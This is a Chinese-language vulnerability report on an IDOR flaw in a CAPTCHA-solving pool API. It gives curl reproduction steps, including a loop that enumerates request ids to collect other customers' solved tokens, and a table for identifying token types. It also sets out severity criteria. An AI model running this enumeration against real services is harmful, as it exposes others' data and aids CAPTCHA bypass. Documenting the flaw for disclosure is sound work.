# 验证码求解池 /api/turnstile/poll 无归属校验（IDOR）

## 指纹
公开 HTTP 求解 API，典型两段式：

- `POST /api/turnstile/request`  body `{"sitekey":"<SITEKEY>","source":"<action>"}` → `{"ok":true,"request_id":"84453153412"}`
- `GET  /api/turnstile/poll?id=<request_id>` → `{"ok":true,"status":"ready","token":"1.Hka2..."}`

request_id 为短数字（11 位），服务端仅按 id 取结果，不校验归属/会话，也不校验 sitekey/action（见下「参数语义」）。

## 前置
- 无需账号、Cookie、Token；本机有系统代理时必须 `--noproxy '*'`（代理页会造假 200/空响应）。
- 一个可用 sitekey（从任意使用该求解池的站点前端 data-sitekey 取），仅 request 阶段用，poll 阶段与 sitekey 无关。

## 复现
```bash
# 0) 建自己的对照
curl -sS --noproxy '*' -X POST https://<SOLVER>/api/turnstile/request -H 'Content-Type: application/json' -d '{"sitekey":"<SITEKEY>","source":"auth"}'
# 1) 不建任务，直接 poll 相邻/递减 id
for i in $(seq <id-1> -1 <id-100>); do curl -sS --noproxy '*' "https://<SOLVER>/api/turnstile/poll?action=auth&id=$i"; echo; sleep 3; done
```
判据（需同时满足）：未创建 id 返回 status=ready+内容；同 id 重复请求值完全相同；自有 id 与相邻 id token 不同；id 增速远大于自身请求数；action/sitekey 参数任意值结果不变。

## 参数语义（2026-11-18 实测）
- 只认 `id`；`action` / `sitekey` / `type` / `token_type` / 不传 action 结果完全相同 ⇒ 不能按 action/sitekey/type 定向捞取。
- 不支持批量：`id[]=a` → ERROR_WRONG_CAPTCHA_ID；`id=a,b` → 只回 a；`id=a&id=b` → 只回 b（PHP 取末值）。
- 不存在/未创建 id → `{"ok":false,...,"error":"ERROR_WRONG_CAPTCHA_ID"}`；求解失败任务 → `ERROR_CAPTCHA_UNSOLVABLE`。
- 结果池是**跨客户全局队列**：同一窗口内混有不同验证码类型，说明不是单站点自有池，而是后端所接商业/共享求解器。

## 结果类型识别（用于快速定性与定级）
| token 形态 | 类型 | 备注 |
|---|---|---|
| `1.<~850B>` | Cloudflare Turnstile | 与目标 sitekey 相同时可直接填 cf-turnstile-response（单次有效、短 TTL） |
| `P1_eyJ0eXAiOiJKV1Qi...` | hCaptcha 类响应票据 | header {"typ":"JWT","alg":"HS256"}；payload 是 **msgpack 二进制**（不是 JSON），claims: pd/exp(分钟级)/passkey(0.7-1.5KB 密文)/sitekey(UUID)/kr/shard_id；无 iss/aud/sub/scope |
| `0cAF...` 2.3-2.7KB | reCAPTCHA 形态 token | 首 6 字节 base64 解码恒为 d1c005716780，类 protobuf 头；**不是** cf_clearance（后者数百字节、带时间戳/版本段、绑 IP+UA） |
| `click:a/b/c...` | 点击类验证码答案 | 坐标/序号序列 |
| 6-8 位字母数字或数字、整句文本、`Array` | 图片/文本验证码明文答案 | `Array` 是 PHP 数组转字符串 bug |

## 定级/结论口径
- 泄漏物是**他人验证码的一次性求解产物**，具备短 TTL、站点/sitekey 绑定、一次使用；不是目标站 API Key/会话/密钥。
- 不要因为 token 里出现 `P1_`+JWT 就误报「凭据泄露」：必须本地解码确认 claims（无 iss/aud/sub、sitekey 为第三方 UUID、exp 仅数分钟），并做一次只读验活（Authorization: Bearer / Cookie 打目标受保护页，与匿名基线逐字段对照）。
- cf_clearance 需实测：带 Cookie 访问目标受 CF 挑战/1015 的路径，判据是挑战消失或 1015 不再触发；仅在无挑战基线上「无差异」不足以证明，但可结合结构（长度/头/时间戳格式）否定。

## 失败/误判
- action 与前端 data-action 不一致（部分实现分池）；id 太旧被清理；走代理拿到统一错误页当有效 JSON；只读到自己任务不算漏洞。